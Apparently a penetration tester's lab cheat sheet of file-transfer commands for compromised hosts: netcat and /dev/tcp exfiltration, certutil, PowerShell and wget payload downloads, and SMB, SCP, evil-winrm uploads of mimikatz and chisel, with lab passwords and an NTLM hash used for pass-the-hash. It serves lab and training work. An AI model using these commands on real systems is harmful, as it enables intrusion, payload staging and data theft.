

### Netcat

simply using cat, when using linux both side
```
cat test.jar > /dev/tcp/10.10.14.8/9001             # from target

nc -nlvp 90001 > test.jar                           # to attacker machine
```
using nc.exe in case of windows
```
nc -nv 10.5.19.93 1234 < test.txt                    # from attacker machine

nc.exe -nlvp 1234 > test.txt                         # to target
```

### HTTP Server

Start HTTP Server on kali
```
service apache2 start

python -m SimpleHTTPServer 80`

python -m http.server 80 `
```
Fetch file on target

##### Certutil
```
certutil -urlcache -f http://10.10.19.3/payload.exe payload.exe
```
##### Powershell
```
powershell -c (New-Object Net.WebClient).DownloadFile('http://ip-addr:port/file', 'output-file')
```
```
Invoke-WebRequest http://10.50.47.247/SharpHound.exe -OutFile SharpHound.exe
```
##### Wget
```
wget http://10.17.107.227/exploit.c -P /tmp/
```

##### Curl
```
curl -O http://10.50.138.14/nmap`
```


### FTP Server

Start FTP Server on kali using pyftpdlib (sudo apt-get install pure-ftpd)
```
python -m pyftpdlib -p 21
```
Fetch file by connecting to FTP server
```
ftp IP
get <filname>
```
The trick is to create a file with all the FTP commands we need, and run it all at once

### SMB Server
```
# Starting SMB Server on kali

sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py kali .  

# Fetching file from kali

copy \\10.17.107.227\kali\reverse.exe C:\PrivEsc\reverse.exe

# Fetching file to kali

copy 20250314223129_BloodHound.zip \\10.10.16.3\kali\20250314223129_BloodHound.zip
```




### SSH SCP (Secure Copy Protocol)
- SSH File transfer using linux `SCP`(Secure Copy Protocol)
    - Requirement - SSH credentials
        - From Local to Remote (kali to compromised)
            - Syntex
                - `scp [file_name]  remoteuser@remotehost:/remote/directory`
            - example
                - `scp test.txt jayesh@10.143.90.2:/home/jayesh`
            - To Non standard SSH port (when our SSH server is listening on a non-standard port.)
                - Syntex
                    - `scp -P port source_file user@hostname:destination_file`
                - example
                    - `scp -P 2222 test2.txt jayesh@10.143.90.2:/home/jayesh/`
        - From Remote machine to local (compromised to kali)
            - Syntex
                -`scp user@remotehost:/home/user/file_name .`
            - example
                - `scp jayesh@10.143.90.2:/home/jayesh/test1.txt .`
                - `scp sian.gill@za.tryhackme.com@thmjmp1.za.tryhackme.com:C:/Users/sian.gill/20240418155122_BloodHound.zip .`
        - From Remote Host to Another Remote Host
            - Syntex
                - `scp user@remotehost:/home/user/file_name user2@remotehost2.com:/remote/directory`

### TRANSFER OPTIONS WHEN YOU ARE PIVOTED
Evil-weinrm is better option in case you have it open.
##### Evil-winrm

Connecting via winrm
```
evil-winrm -i '10.200.141.150' -u 'sam' -p 'Cayde@123'
```
**Uploading on windows in Temp directory**
```
mkdir Temp
```
```
upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe C:\Users\sam\Temp\mimi.exe
```
```
upload /home/kali/Downloads/chisel C:\Users\Administrator\Temp\chisel.exe
```
**Downloading same as uploading**
```
download [REMOTE_FILEPATH] [LOCAL_FILEPATH]
```
**Loading Powershell Scripts** 
```
`evil-winrm -u Administrator -H '37db630168e5f82aafa8461e05c6bbd1' -i 10.200.141.150 -s /usr/share/windows-resources/powersploit/Recon/`
```
Later you can run scripts uplaoded for example as below
```
Invoke-Portscan.ps1
```


### RDP

Accessing file via RDP from kali with `/drive` option
```
xfreerdp /v:10.200.141.150 /u:sam /p:Cayde@123 +clipboard /dynamic-resolution /drive:/usr/share/windows-resources/mimikatz,share
```
Accessing on widows
```
\\tsclient\share\x64\mimikatz.exe
```


